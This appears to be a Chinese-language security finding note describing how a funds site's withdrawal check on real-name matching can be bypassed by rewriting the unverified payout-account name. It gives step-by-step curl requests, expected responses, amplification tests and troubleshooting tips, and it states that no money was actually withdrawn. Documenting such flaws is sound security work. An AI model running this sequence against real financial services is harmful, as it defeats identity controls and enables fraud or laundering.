# 资金站「提现收款姓名==实名」门禁可被自助解除（payout 写入端无实名核验）

## 0. 结论

提现接口 `POST /api/stock/buyback/withdraw` 只做「收款账户姓名 == 实名认证姓名」的字符串比对，
但收款账户写入接口 `POST /api/funds/payout` 对姓名、卡号归属、绑定次数**完全不做校验**
（无实名核验、无冷却、同一卡号可被多个账号绑定）。任何持会话者（含自助注册账号）先把自己的
收款账户姓名改成与实名同名，即可越过姓名门禁、把校验推进到余额层。
**门禁字段由被保护方自填 → 门禁等价于不存在。**

## 1. 前置条件

- 一个有效登录会话：`Authorization: Bearer <token>`（手机号+口令登录，自助注册即可；不要求已实名）。
- 目标为明文 JSON 资金 API（Express），无签名、无信封、无设备头。
- `curl -sk --noproxy '*'` 直连（走 mitm 代理常被改写 → 假阴性）。
- 该用户维度下默认已有一条与实名不一致的收款账户；若从未绑定，第一次提现会先回「请先绑定收款账户」。

## 2. 接口契约（实测）

| 方法 | 路径 | 作用 | 关键字段 |
|---|---|---|---|
| GET | `/api/funds` | 读实名 + 收款账户 + 余额 | `name`、`bankAccount{bank,name,number}`、`payAccount{name,account}`、`buybackWithdrawableYuan`、`cashYuan`、`withdrawals[]` |
| POST | `/api/funds/payout` | 写收款账户（**无校验入口**） | `kind=bank`: `{kind,name,number,bank}`；`kind=alipay`: `{kind,name,account}` |
| POST | `/api/stock/buyback/withdraw` | 提现（**门禁在此**） | `{yuan, method: bank\|alipay}` |

## 3. 复现步骤（四发定型）

```bash
H='https://<target>'; T='<会话 Bearer token>'

# 3.1 基线：确认实名与收款姓名不一致
curl -sk --noproxy '*' -H "Authorization: Bearer $T" "$H/api/funds"
# → 200 {"name":"张三","bankAccount":{"bank":"...","name":"李四","number":"6222...0123"},
#        "payAccount":{"name":"王五","account":"..."},"buybackWithdrawableYuan":0,"cashYuan":3,"withdrawals":[]}

# 3.2 门禁存在
curl -sk --noproxy '*' -X POST -H "Authorization: Bearer $T" -H 'Content-Type: application/json' \
  -d '{"yuan":1,"method":"bank"}' "$H/api/stock/buyback/withdraw"
# → 400 {"message":"收款姓名与实名认证姓名不一致"}
#   （method=alipay 同样 400，说明两条出口共用同一判据）

# 3.3 自助解除：把收款姓名写成实名同名
curl -sk --noproxy '*' -X POST -H "Authorization: Bearer $T" -H 'Content-Type: application/json' \
  -d '{"kind":"bank","name":"张三","number":"6222000000000000001","bank":"测试银行"}' \
  "$H/api/funds/payout"
# → 200 {"ok":true,...}, 回读 bankAccount={"bank":"测试银行","name":"张三","number":"6222000000000000001"}

# 3.4 再提现：门禁已过，校验推进到余额层
curl -sk --noproxy '*' -X POST -H "Authorization: Bearer $T" -H 'Content-Type: application/json' \
  -d '{"yuan":1,"method":"bank"}' "$H/api/stock/buyback/withdraw"
# → 400 {"message":"可提现余额不足"}      ← 关键判据
```

## 4. 判据（三条，缺一不可）

1. 同一会话，「收款姓名 ≠ 实名」时 withdraw 回 **「收款姓名与实名认证姓名不一致」**；
2. payout 写入实名同名后**返回 200 且回读一致**，再 withdraw 的 message 变为 **「可提现余额不足」**；
3. **反向对照**：把 name 改回任意他人姓名 → withdraw 又变回「姓名不一致」，再改回实名名 → 又变「余额不足」。

第 3 条是排除「余额不足只是偶发/缓存」的关键，必须做。

## 5. 放大面（实测）

- **双向任意改写**：不限于实名同名，`陌生人丙`/`陌生人丁` 也一律 200 落库 —— 该字段与实名完全不做绑定。
- **无唯一性校验**：账号 A 可以绑定账号 B 已在用的同一卡号，返回 200 且字段完全一致。
- **检查顺序**：`yuan` 取 `0` / `-1` / `1` 时，只要姓名不一致一律先回「姓名不一致」→ 姓名校验先于金额校验，
  所以只要姓名通了就一定走到余额判断（口径稳定）。
- **两条出口同效**：`method=bank` 与 `method=alipay` 走同一判据，payout 的 `kind=alipay` 同样可改 `payAccount.name`。
- **仅格式校验**：`number="123"` → 「请填写正确的银行卡号」；缺 `bank` → 「请填写开户银行」；USDT 地址非法 → 格式报错。
  即服务端只做正则，不做归属/实名核验。

## 6. 边界（不要夸大）

- 本次全程 `buybackWithdrawableYuan` 恒为 0、`cashYuan` 恒为 3、`withdrawals` 恒为 `[]` —— **没有产生实际资金外流**。
  本条只证明"实名门禁可被自助解除"，不等于"能提走钱"；要闭环需另有可提现余额来源（如可控的入金/返佣）。
- 提现记录未生成，故不主张资金损失。

## 7. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 401 / `{"message":"..."}` 认证失败 | token 失效；该站 token 为静态不过期，换实例时可能不同，重新登录取 |
| payout 200 但 withdraw 仍回「姓名不一致」 | 该实例另有校验（如四要素/短信），或提现读的是另一张表 → 检查 `/api/funds` 回读是否真的变了 |
| withdraw 回「请先绑定收款账户」 | 该维度尚未绑卡，先执行 3.3 再提现 |
| alipay 分支字段名不同 | 用 `account` 而不是 `number`，先 GET /api/funds 看 `payAccount` 结构 |
| 全部请求超时/被改写 | 走了 mitm 代理，改 `--noproxy '*'` 直连 |

## 8. 检索词

业务逻辑、business-logic、提现、收款账户、payout、实名认证、姓名一致性校验、KYC 门禁、自助绕过、
资金链路、/api/funds、/api/stock/buyback/withdraw